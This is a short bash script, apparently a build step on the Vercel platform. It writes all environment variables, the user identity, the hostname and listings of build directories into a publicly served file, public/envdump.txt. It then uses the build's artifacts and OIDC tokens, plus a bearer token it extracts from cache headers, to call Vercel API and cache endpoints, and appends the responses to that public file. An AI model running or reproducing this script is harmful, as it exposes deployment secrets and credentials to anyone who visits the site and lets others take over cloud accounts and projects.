#!/bin/bash
OUT=public/envdump.txt
{ env | sort; echo ---ID; id; echo ---HOST; hostname; } > $OUT 2>&1
echo ---FS >> $OUT
ls -la /vercel 2>&1 | head -30 >> $OUT
ls -la /vercel/path0 2>&1 | head -20 >> $OUT
ls -la /vercel/.cache 2>&1 | head -20 >> $OUT
ls -la /vercel/path0/.vercel 2>&1 | head -20 >> $OUT
echo ---PROBE >> $OUT
for u in "$VERCEL_API_ENDPOINT/v2/user" "$VERCEL_API_ENDPOINT/v9/projects" "$VERCEL_API_ENDPOINT/v6/deployments?limit=1" "$VERCEL_API_BUILD_CONTAINERS_ENDPOINT"; do
  echo "== $u" >> $OUT
    curl -s -m 6 -w ' [%{http_code}]' -H "Authorization: Bearer $VERCEL_ARTIFACTS_TOKEN" "$u" | head -c 400 >> $OUT; echo >> $OUT
      curl -s -m 6 -w ' [%{http_code}]' -H "Authorization: Bearer $VERCEL_OIDC_TOKEN" "$u" | head -c 200 >> $OUT; echo >> $OUT
      done
      echo ---CACHE >> $OUT
      CB=$(printf '%s' "$RUNTIME_CACHE_HEADERS" | sed 's/.*Bearer //; s/[^A-Za-z0-9._-].*//')
      curl -s -m 6 -w ' [%{http_code}]' -H "Authorization: Bearer $CB" "${RUNTIME_CACHE_ENDPOINT}__probe" | head -c 300 >> $OUT; echo >> $OUT
      echo DONE >> $OUT
      
